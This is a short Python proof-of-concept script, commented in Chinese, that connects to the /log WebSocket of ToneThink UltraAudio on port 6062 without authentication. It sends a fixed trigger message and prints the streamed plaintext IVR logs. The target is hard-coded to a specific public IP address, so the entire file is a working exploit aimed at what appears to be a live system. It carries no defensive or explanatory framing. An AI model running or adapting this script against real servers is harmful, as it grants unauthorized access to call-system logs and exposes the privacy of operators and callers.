#!/usr/bin/env python3
# UltraAudio /log WebSocket 未授权实时日志流监听
# 目标: ToneThink UltraAudio (默认 6062 端口)
import socket, base64, os, time, sys, threading
host, port = "39.107.141.153", 6062
s = socket.create_connection((host, port), timeout=10)
key = base64.b64encode(os.urandom(16)).decode()
s.sendall((f"GET /log HTTP/1.1\r\nHost: {host}:{port}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n").encode())
time.sleep(1); s.recv(4000)  # 101
p = b'hello,I want monitor IVR'; m = os.urandom(4)
s.sendall(bytes([0x81, 0x80 | len(p)]) + m + bytes(b ^ m[i % 4] for i, b in enumerate(p)))
s.settimeout(60)
while True:
    try:
        d = s.recv(8192)
        if not d: break
        # 帧内明文日志含 <br> 分隔; 剥帧头后即可读
        sys.stdout.write(d[2:].decode(errors='replace'))
    except socket.timeout: break